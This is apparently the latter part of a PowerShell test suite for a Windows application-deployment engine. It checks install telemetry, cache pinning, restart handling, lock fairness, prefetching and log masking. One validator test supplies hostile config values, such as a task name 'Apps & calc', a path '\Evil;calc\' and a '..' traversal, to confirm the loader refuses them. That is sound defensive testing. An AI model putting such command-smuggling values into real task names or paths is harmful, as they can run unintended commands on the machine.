    $c = New-AppTestConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'Finished:CompletedWithFollowUp' 'not green'
    $p = Get-Pkg (Get-Result $c) 'Vendor.Never'
    Assert-Equal "$($p.status) $($p.verification) $($p.outcome) $($p.failureClass)" 'Succeeded Failed InstallerSucceededVerificationFailed Verification' 'exit code 0 alone is not proof'
    Assert-False (@($script:Sim.Probes) -match '(?i)systemprofile') 'the SYSTEM profile is never used for per-user evidence'
}

$tests['engine 1.11.0: status.json telemetry: currentPackage while installing, counts, downloads, lastProgressUtc, heartbeat, elapsed time'] = {
    $p = New-SimPackage 'Git.Git'
    Reset-Sim @($p, (New-SimPackage 'Gone.Package' 'notfound'))
    $c = New-AppTestConfig $script:Sim.Packages
    $c.packages[0].tier = 3; $c.packages[0].iconId = 'git'
    $script:Seen = $null
    $script:TestConfig = $c
    $script:Sim.InstallCheck = { param($s) if (-not $script:Seen) { $script:Seen = Get-SimStatus $script:TestConfig } }
    Assert-Equal (Invoke-WdaMain $c) 'Finished:CompletedWithFailures' 'finished'
    $cp = $script:Seen.currentPackage
    Assert-Equal "$($cp.id) $($cp.name) $($cp.iconId) $($cp.tier) $($cp.operation)" 'winget:git.git App Git.Git git 3 install' 'currentPackage while installing'
    Assert-True ([bool] $cp.startedUtc) 'currentPackage.startedUtc'
    Assert-True ($null -ne $script:Seen.counts -and $null -ne $script:Seen.downloads) 'counts and downloads while installing'
    $s = Get-SimStatus $c
    Assert-Equal "$($s.counts.processed) $($s.counts.verified) $($s.counts.failed) $($s.counts.unverified) $($s.counts.pending)" '2 1 1 0 0' 'counts at the end'
    Assert-Equal "$($s.downloads.active) $($s.downloads.verifiedCached)" '0 0' 'downloads'
    Assert-True ([bool] $s.lastProgressUtc -and [bool] $s.heartbeatUtc) 'progress and heartbeat times'
    Assert-True ($s.stageElapsedSeconds -ge 0) 'elapsed seconds'
    Assert-Equal $s.currentPackage $null 'no current package when nothing is worked on'
    Assert-True ($null -ne $s.breakdown -and $null -ne $s.pipeline) 'the existing fields are kept'
}

$tests['engine 1.11.0: a cached install is pinned to the downloaded version; if that version left the source it installs online, with the reason recorded'] = {
    $v = New-SimPackage 'Vendor.Moved' 'version-gone'; $v.Download = @{ Type = 'exe'; Version = '2.0.0' }
    $ok = New-SimPackage 'Vendor.Same'; $ok.Download = @{ Type = 'exe'; Version = '3.1.0' }
    $fail = New-SimPackage 'Vendor.NoDownload'; $fail.Download = @{ Type = 'exe'; Exit = [int] 0x8A150008 }
    Reset-Sim @($v, $ok, $fail)
    $c = New-DlConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'all installed'
    Assert-True (($ok.Args -join ' ') -match '--version 3\.1\.0') "pinned: $($ok.Args -join ' ')"
    Assert-Equal $v.InstallCalls 2 'pinned attempt, then online'
    Assert-False ((@($v.AllArgs)[-1] -join ' ') -match '--version') 'the online install is not pinned'
    $r = Get-Result $c
    $x = Get-Pkg $r 'Vendor.Moved'
    Assert-Equal "$($x.installMethod) $($x.cacheMissReason) $($x.attempts)" 'online versionLeftSource 1' 'reason recorded; one attempt'
    Assert-Equal (Get-Pkg $r 'Vendor.Same').installMethod 'cache' 'the verified download was used'
    $n = Get-Pkg $r 'Vendor.NoDownload'
    Assert-Equal "$($n.installMethod) $($n.cacheMissReason)" 'online downloadFailed' 'a failed download is the reason it was downloaded again'
    Assert-Equal "$($r.timing.cacheMissReasons.versionLeftSource) $($r.timing.cacheMissReasons.downloadFailed)" '1 1' 'counted in the stage timing'
}

$tests['engine 1.11.0: timing separates WinGet initialization, resolution, download, hash, staging, lock wait, installation, verification, retry delay and gaps'] = {
    $a = New-SimPackage 'Vendor.A'; $a.Download = @{ Type = 'exe'; Seconds = 30 }; $a.Minutes = 2
    $b = New-SimPackage 'Vendor.B' 'fail-once'; $b.Minutes = 1
    Reset-Sim @($a, $b)
    $c = New-DlConfig $script:Sim.Packages
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'installed'
    $r = Get-Result $c
    $bd = $r.timing.breakdownSeconds
    foreach ($k in 'wingetInit', 'resolution', 'download', 'hash', 'waitingForDownload', 'staging', 'waitingForLock', 'install', 'verification', 'retryDelay', 'gapBetweenInstalls') { Assert-True ($null -ne $bd.$k) "breakdown $k" }
    Assert-True ($bd.install -ge 180) "install time measured ($($bd.install))"
    Assert-True ($bd.retryDelay -ge 60) "retry delay recorded ($($bd.retryDelay))"
    Assert-True ($bd.gapBetweenInstalls -ge 0) 'gap recorded'
    $pa = Get-Pkg $r 'Vendor.A'
    foreach ($k in 'downloadSeconds', 'installSeconds', 'resolutionSeconds', 'lockWaitSeconds', 'stagingSeconds', 'verificationSeconds', 'hashSeconds') { Assert-True ($null -ne $pa.timing.$k) "package timing $k" }
    Assert-False ((Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\engine.log') -Raw) -match 'Win32_Product') 'no Win32_Product'
}

function Set-SimDeclined { param([string] $StateDir, [string] $Boot) New-Item -ItemType Directory -Path $StateDir -Force | Out-Null; Set-Content -LiteralPath (Join-Path $StateDir 'restart-declined.json') -Value ('{ "declinedUtc": "2026-10-19T15:00:00Z", "bootTimeUtc": "' + $Boot + '", "reason": "the coordinated restart limit (3) was reached" }') }

$tests['engine 1.11.0: boot times are compared as dates with 240 s tolerance (text otherwise; unknown never matches)'] = {
    Assert-True (Test-WdaSameBoot '2026-12-04T01:00:00Z' '2026-12-04T01:03:59Z') 'within 240 s'
    Assert-False (Test-WdaSameBoot '2026-12-04T01:00:00Z' '2026-12-04T01:05:00Z') 'five minutes apart: another boot'
    Assert-True (Test-WdaSameBoot '2026-12-04T01:00:00Z' '2026-12-04T01:00:01.5000000Z') 'different formats of the same instant'
    Assert-False (Test-WdaSameBoot 'unknown' 'unknown') 'unknown is never the same boot'
    Assert-False (Test-WdaSameBoot '' '2026-12-04T01:00:00Z') 'empty'
    Assert-True (Test-WdaSameBoot 'boot-1' 'boot-1') 'text equality otherwise'
}

$tests['engine 1.11.0: the orchestrator declines further restarts: the request is withdrawn, the run continues, the packages become restart follow-ups'] = {
    Reset-Sim @((New-SimPackage 'Vendor.NeedsReboot' 'reboot-now'), (New-SimPackage 'Vendor.Finish' 'reboot-finish'), (New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartOwner = 'orchestrator' }
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'requested'
    $req = Join-Path $c.dataRoot 'state\restart-requests\applications.json'
    Assert-True (Test-Path -LiteralPath $req) 'request written'
    # A refusal from an earlier boot does not apply.
    Set-SimDeclined (Join-Path $c.dataRoot 'state') 'boot-9'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'an old refusal is ignored'
    Set-SimDeclined (Join-Path $c.dataRoot 'state') 'boot-0'
    $o = Invoke-WdaMain $c
    Assert-Equal $o 'Finished:CompletedWithFollowUp' 'continues without the restart'
    Assert-False (Test-Path -LiteralPath $req) 'own request withdrawn'
    Assert-False $script:Sim.RebootRequested 'never restarts itself'
    $r = Get-Result $c
    $n = Get-Pkg $r 'Vendor.NeedsReboot'
    Assert-Equal $n.status 'RequiresRestart' 'needs-restart-first package is a restart follow-up'
    Assert-True ($n.message -match 'Not installed: it needs a restart first, which the deployment declined') "message: $($n.message)"
    Assert-Equal (Get-Pkg $r 'Git.Git').status 'Succeeded' 'the other packages were installed'
    Assert-False (Test-Path -LiteralPath (Join-Path $c.dataRoot 'state\restart-requests\applications.json')) 'no new request after the refusal'
}

$tests['engine 1.11.0: the security run reads the refusal from the main state folder and requests below its own data folder'] = {
    Reset-Sim @((New-SimPackage 'Vendor.Av' 'reboot-now'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartOwner = 'orchestrator'; taskName = 'SecuritySoftware' }
    $main = $c.dataRoot
    $c.dataRoot = Join-Path $main 'Security'
    $c.restartRequestsDir = 'C:\ProgramData\WindowsDeploymentBuilder\state\restart-requests' # informational only: never used
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'requested'
    Assert-True (Test-Path -LiteralPath (Join-Path $main 'Security\state\restart-requests\securitySoftware.json')) 'request in its own data folder (the orchestrator reads it), owner securitySoftware'
    Assert-False (Test-Path -LiteralPath (Join-Path $main 'state\restart-requests')) 'never the absolute configured folder'
    Set-SimDeclined (Join-Path $main 'state') 'boot-0'
    Assert-Equal (Invoke-WdaMain $c) 'Finished:CompletedWithFollowUp' 'continues after the refusal'
    Assert-Equal (Get-Pkg (Get-Result $c) 'Vendor.Av').status 'RequiresRestart' 'a restart follow-up'
}

$tests['engine 1.11.0: Request-WdaReboot saves the state first; a request that cannot be written is not counted'] = {
    Reset-Sim @((New-SimPackage 'Vendor.NeedsReboot' 'reboot-now'))
    $c = New-AppTestConfig $script:Sim.Packages -Overrides @{ restartOwner = 'orchestrator' }
    # The request folder cannot be created: a file has its name.
    New-Item -ItemType Directory -Path (Join-Path $c.dataRoot 'state') -Force | Out-Null
    Set-Content -LiteralPath (Join-Path $c.dataRoot 'state\restart-requests') -Value 'x'
    Assert-Equal (Invoke-WdaMain $c) 'RebootDeferred' 'deferred, never a self-restart'
    Assert-False $script:Sim.RebootRequested 'no restart'
    $st = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\state.json') -Raw | ConvertFrom-Json
    Assert-Equal $st.reboots 0 'not counted'
    Remove-Item -LiteralPath (Join-Path $c.dataRoot 'state\restart-requests') -Force
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForRestart' 'the next start requests it'
    $st = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\state.json') -Raw | ConvertFrom-Json
    Assert-Equal $st.reboots 1 'counted once, saved with the request'
}

$tests['engine 1.11.0: install-lock fairness: a waiting Windows Update goes first (bounded); stale or own waiting files are ignored; own wait is announced'] = {
    Reset-Sim @((New-SimPackage 'Git.Git'), (New-SimPackage '7zip.7zip'))
    $c = New-AppTestConfig $script:Sim.Packages
    $wdir = Join-Path $c.dataRoot 'state\install-lock.waiting'
    New-Item -ItemType Directory -Path $wdir -Force | Out-Null
    Set-Content -LiteralPath (Join-Path $wdir 'windowsUpdate.json') -Value ('{ "owner": "windowsUpdate", "sinceUtc": "' + $script:Sim.Now.ToString('o') + '", "bootTimeUtc": "boot-0" }')
    Set-Content -LiteralPath (Join-Path $wdir 'applications.json') -Value ('{ "owner": "applications", "sinceUtc": "' + $script:Sim.Now.ToString('o') + '", "bootTimeUtc": "boot-0" }')
    $start = $script:Sim.Now
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'installed after the pause'
    $twos = @($script:Sim.Waits | Where-Object { $_ -eq 2 }).Count
    Assert-True ($twos -ge 150 -and $twos -le 302) "paused in 2 s steps, at most 5 min per package ($twos)"
    Assert-True ((Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\engine.log') -Raw) -match 'windowsUpdate is waiting for the install lock; letting it go first') 'logged'
    # Stale (older than 30 min) or from another boot: no pause.
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $wdir = Join-Path $c.dataRoot 'state\install-lock.waiting'
    New-Item -ItemType Directory -Path $wdir -Force | Out-Null
    Set-Content -LiteralPath (Join-Path $wdir 'windowsUpdate.json') -Value ('{ "owner": "windowsUpdate", "sinceUtc": "' + $script:Sim.Now.AddMinutes(-31).ToString('o') + '", "bootTimeUtc": "boot-0" }')
    Set-Content -LiteralPath (Join-Path $wdir 'drivers.json') -Value ('{ "owner": "drivers", "sinceUtc": "' + $script:Sim.Now.ToString('o') + '", "bootTimeUtc": "boot-7" }')
    Assert-Equal (Invoke-WdaMain $c) 'Finished:Succeeded' 'installed'
    Assert-Equal @($script:Sim.Waits | Where-Object { $_ -eq 2 }).Count 0 'no pause for stale or other-boot waiters'
    # While this engine waits for a lock held by another engine, its own waiting file exists; it is removed afterwards.
    Reset-Sim @((New-SimPackage 'Git.Git'))
    $c = New-AppTestConfig $script:Sim.Packages
    $script:SawOwnWaiting = $false
    $orig = ${function:Wait-WdbLockPoll}
    $script:OwnWaitingFile = Join-Path $c.dataRoot 'state\install-lock.waiting\applications.json'
    Set-Item -Path function:script:Wait-WdbLockPoll -Value { $script:Sim.LockPolls++; if (Test-Path -LiteralPath $script:OwnWaitingFile) { $script:SawOwnWaiting = $true } }
    $held = Enter-WdbInstallLock $c.dataRoot 'WindowsUpdate' 0
    try { Assert-Equal (Invoke-WdaMain $c) 'WaitingForLock' 'waits for the lock' }
    finally { Exit-WdbInstallLock $held; Set-Item -Path function:script:Wait-WdbLockPoll -Value $orig }
    Assert-True $script:SawOwnWaiting 'own waiting file written while waiting'
    Assert-False (Test-Path -LiteralPath $script:OwnWaitingFile) 'removed afterwards'
}

$tests['engine 1.9.0: the data folder and task are data too: a share, a relative path or an unusual task name is refused'] = {
    Reset-Sim @()
    $c = New-AppTestConfig @()
    $file = Join-Path $c.configDirectory 'applications-config.json'
    $orig = [IO.File]::ReadAllText($file)
    foreach ($bad in @(@{ dataRoot = '\\\\host\\share' }, @{ dataRoot = 'C:\\ProgramData\\..\\Windows' }, @{ dataRoot = 'ProgramData' }, @{ taskPath = '\\Evil;calc\\' }, @{ taskName = 'Apps & calc' })) {
        $j = $orig | ConvertFrom-Json
        foreach ($k in $bad.Keys) { $j.$k = $bad[$k] -replace '\\\\', '\' }
        [IO.File]::WriteAllText($file, ($j | ConvertTo-Json -Depth 10))
        $threw = $false
        try { $null = Get-WdaConfig $file } catch { $threw = $true }
        Assert-True $threw "refused: $(($bad.Keys | ForEach-Object { "$_=$($bad[$_])" }) -join ' ')"
    }
    [IO.File]::WriteAllText($file, $orig)
    Assert-Equal (Get-WdaConfig $file).taskName 'Applications' 'the generated configuration is accepted'
}

$tests['engine 1.9.0: text in the report is masked and cleaned: URL credentials, signed-URL parameters, user paths, invisible characters'] = {
    Assert-Equal (Protect-WdaText '  Signature      : Valid (Vendor Inc)') '  Signature      : Valid (Vendor Inc)' 'report labels are not masked'
    Assert-Equal (Protect-WdaText 'from https://dl.example.invalid/a.exe?X-Amz-Credential=AKIA1&X-Amz-Signature=dead&sig=abc&lang=en done') 'from https://dl.example.invalid/a.exe?X-Amz-Credential=[hidden]&X-Amz-Signature=[hidden]&sig=[hidden]&lang=en done' 'signed-URL parameters'
    Assert-Equal (Protect-WdaText 'cache C:\Users\Alex\AppData\Local\Temp\x.exe') 'cache C:\Users\<user>\AppData\Local\Temp\x.exe' 'user name in a profile path'
    Assert-Equal (Protect-WdaText ("evil" + [char] 0x202E + "exe.txt" + [char] 0x9B + "2J")) 'evilexe.txt 2J' 'direction overrides and C1 controls removed'
    # A manual Additional Software entry: its address is recorded without credentials.
    Reset-Sim @()
    $c = New-AppTestConfig @() -Additional @(@{ id = 'm1'; name = 'Manual app'; execution = 'manual'; installerType = 'exe'; sha256 = ''; silentArgs = @(); fileName = ''; downloadUrl = 'https://user:pw@dl.example.invalid/setup.exe?sig=abc123' })
    $null = Invoke-Logons $c
    $r = Get-Result $c
    $x = @($r.additionalSoftware | Where-Object { $_.id -eq 'm1' })[0]
    if (-not $x) { $x = @($r.additional | Where-Object { $_.id -eq 'm1' })[0] }
    Assert-True ($x.message -match 'https://dl\.example\.invalid/setup\.exe\?sig=\[hidden\]' -and $x.message -notmatch 'abc123|user:pw') "manual entry message: $($x.message)"
}

# ------------------------------------------------------------------------------------------------
# Engine 1.12.0 (after physical deployment 6): pump cadence while waiting for Windows Update and the
# security stage's installer downloaded ahead by the main run.
# ------------------------------------------------------------------------------------------------

function Get-SimStateDownload { param([hashtable] $Config, [string] $Key) $j = Get-Content -LiteralPath (Join-Path $Config.dataRoot 'Applications\state.json') -Raw | ConvertFrom-Json; $j.packages.$Key.download }

$tests['engine 1.12.0: while waiting for Windows Update the download pump runs every few seconds, so a finished download frees its slot at once'] = {
    $pk = @(1..6 | ForEach-Object { $s = New-SimPackage "Vendor.Small$_"; $s.Download = @{ Type = 'inno'; Seconds = 10 }; $s })
    Reset-Sim $pk
    $script:Sim.WuTask = $true
    $c = New-DlConfig $script:Sim.Packages -Download @{ concurrentDownloads = 2 } -Overrides @{ gatePollMinutes = 2 }
    $c.coordination.policy = 'concurrent'; $c.coordination.windowsUpdate.enabled = $true
    Set-SimWuState $c '{ "final": null, "starts": 1, "phase": "Searching", "lifecycle": "Searching" }'
    Assert-Equal (Invoke-WdaMain $c) 'WaitingForUpdates' 'no ready marker: waits'
    Assert-Equal "$($script:Sim.Downloads.Count) $($script:Sim.MaxActiveDownloads)" '6 2' 'all six downloaded during a two-minute wait, two at a time (a 60 s pump managed four)'
    foreach ($s in $pk) {
        $d = Get-SimStateDownload $c "winget:$($s.Id.ToLowerInvariant())"
        Assert-Equal $d.status 'Verified' "$($s.Id) verified"
        Assert-True ([double] $d.seconds -le 15) "$($s.Id): a 10 s download is recorded as at most 15 s, not about 60 s ($($d.seconds) s)"
    }
    Assert-Equal "$(@($pk | Where-Object { $_.InstallCalls }).Count)" '0' 'nothing installed before the gate opens'
}

$tests['engine 1.12.0: the main run downloads the security installer ahead (never installs it); the security run takes it over without downloading again'] = {
    $git = New-SimPackage 'Git.Git'; $git.Download = @{ Type = 'inno'; Seconds = 10 }
    $mb = New-SimPackage 'Malwarebytes.Malwarebytes'; $mb.Download = @{ Type = 'exe'; Seconds = 600 }
    Reset-Sim @($git, $mb)
    $ahead = @(@{ packageIdentifier = 'Malwarebytes.Malwarebytes'; source = 'winget'; version = ''; scope = ''; displayName = 'Malwarebytes' }, @{ packageIdentifier = 'bad id!'; source = 'winget' }, @{ packageIdentifier = '9NBLGGH4NNS1'; source = 'msstore' })
    $c = New-DlConfig @($git) -Overrides @{ prefetchOnly = $ahead }
    $o = Invoke-Logons $c
    Assert-Equal $o[-1] 'Finished:Succeeded' 'main run finished'
    Assert-Equal "$($git.InstallCalls) $($git.Reused) $($mb.InstallCalls)" '1 True 0' 'Git installed from its download; Malwarebytes never installed by the main run'
    Assert-Equal (@($script:Sim.Downloads | ForEach-Object { $_.Id }) -join ',') 'Git.Git,Malwarebytes.Malwarebytes' 'the queue downloads first, then the security installer; invalid and Store entries are ignored'
    $log = Get-Content -LiteralPath (Join-Path $c.dataRoot 'Applications\logs\engine.log') -Raw
    Assert-True ($log -match 'Letting 1 download\(s\) for the security software finish') 'the running download finished before the stage ended (bounded wait)'
    $dir = Join-Path $c.dataRoot 'Applications\cache\prefetch_winget_malwarebytes.malwarebytes'
    Assert-Equal @(Get-ChildItem -LiteralPath $dir -File).Count 2 'kept in the main cache: installer and manifest'
    Assert-Equal "$((Get-Pkg (Get-Result $c) 'Malwarebytes.Malwarebytes'))" '' 'not a package of the main result'
    # The security run: <main data folder>\Security, task SecuritySoftware, only the security package.
    $sc = New-DlConfig @($mb) -Overrides @{ taskName = 'SecuritySoftware'; restartOwner = 'orchestrator' }
    $sc.dataRoot = Join-Path $c.dataRoot 'Security'
    $o = Invoke-Logons $sc
    Assert-Equal $o[-1] 'Finished:Succeeded' 'security run finished'
    Assert-Equal "$(@($script:Sim.Downloads | Where-Object { $_.Id -eq 'Malwarebytes.Malwarebytes' }).Count) $($mb.InstallCalls) $($mb.Reused)" '1 1 True' 'no second download; winget install took the verified file'
    Assert-False (Test-Path -LiteralPath $dir) 'moved out of the main cache (it exists once)'
    $e = Get-Pkg (Get-Result $sc) 'Malwarebytes.Malwarebytes'
    Assert-Equal "$($e.installMethod) $($e.download.status)" 'cache Removed' 'installed with the verified download'
    $audit = Get-Content -LiteralPath (Join-Path $sc.dataRoot 'Applications\audit.txt') -Raw
    Assert-True ($audit -match 'downloaded ahead during the main deployment') 'the audit says where the installer came from'
    Assert-True ([double] $e.timing.downloadSeconds -lt 60) "no download time after the release ($($e.timing.downloadSeconds) s)"
}

$tests['engine 1.12.0: a prefetched folder for another package, or any run other than the security run, is never taken over'] = {
    $mb = New-SimPackage 'Malwarebytes.Malwarebytes'; $mb.Download = @{ Type = 'exe'; Seconds = 5 }
    Reset-Sim @($mb)
    $c = New-DlConfig @($mb)
    $src = Join-Path $c.dataRoot 'Applications\cache\prefetch_winget_malwarebytes.malwarebytes'
    Assert-Equal (Get-WdaPrefetchSource $c 'winget:malwarebytes.malwarebytes') '' 'the main run never adopts'
    $sc = New-DlConfig @($mb) -Overrides @{ taskName = 'SecuritySoftware' }
    $sc.dataRoot = Join-Path $c.dataRoot 'Security'
    Assert-Equal (Get-WdaPrefetchSource $sc 'winget:malwarebytes.malwarebytes') $src 'the security run looks in the main cache'
    New-Item -ItemType Directory -Path $src -Force | Out-Null
    [IO.File]::WriteAllText((Join-Path $src 'Other.App_1.0_Machine_X64_exe_en-US.exe'), 'MZ')
    [IO.File]::WriteAllText((Join-Path $src 'Other.App_1.0_Machine_X64_exe_en-US.yaml'), (New-SimManifest 'Other.App' (Get-SimDownloadSpec $mb) ('AB' * 32)))
    $o = Invoke-Logons $sc
    Assert-Equal $o[-1] 'Finished:Succeeded' 'installed'
    Assert-Equal @($script:Sim.Downloads | Where-Object { $_.Id -eq 'Malwarebytes.Malwarebytes' }).Count 1 'a manifest for another identifier is ignored: downloaded normally'
    Assert-True (Test-Path -LiteralPath $src) 'the foreign folder is left alone'
}

foreach ($name in $tests.Keys) {
    try {
        & $tests[$name]
        $script:Passed++
        Write-Output "  ok    $name"
    } catch {
        $script:Failures++
        Write-Output "  FAIL  $name`n        $($_.Exception.Message)`n        $($_.InvocationInfo.PositionMessage -replace "`n", "`n        ")"
    }
}
# Junctions created by the traversal scenario are removed first (without following them).
Get-ChildItem -LiteralPath ([IO.Path]::GetTempPath()) -Filter 'wda-test-portable-*' -Directory -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem -LiteralPath $_.FullName -Recurse -Directory -Attributes ReparsePoint -ErrorAction SilentlyContinue | ForEach-Object { [IO.Directory]::Delete($_.FullName) } }
Get-ChildItem -LiteralPath ([IO.Path]::GetTempPath()) -Filter 'wda-test-*' -Directory -ErrorAction SilentlyContinue | Remove-Item -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "$($script:Passed) passed, $($script:Failures) failed"
if ($script:Failures -gt 0) { exit 1 }
exit 0
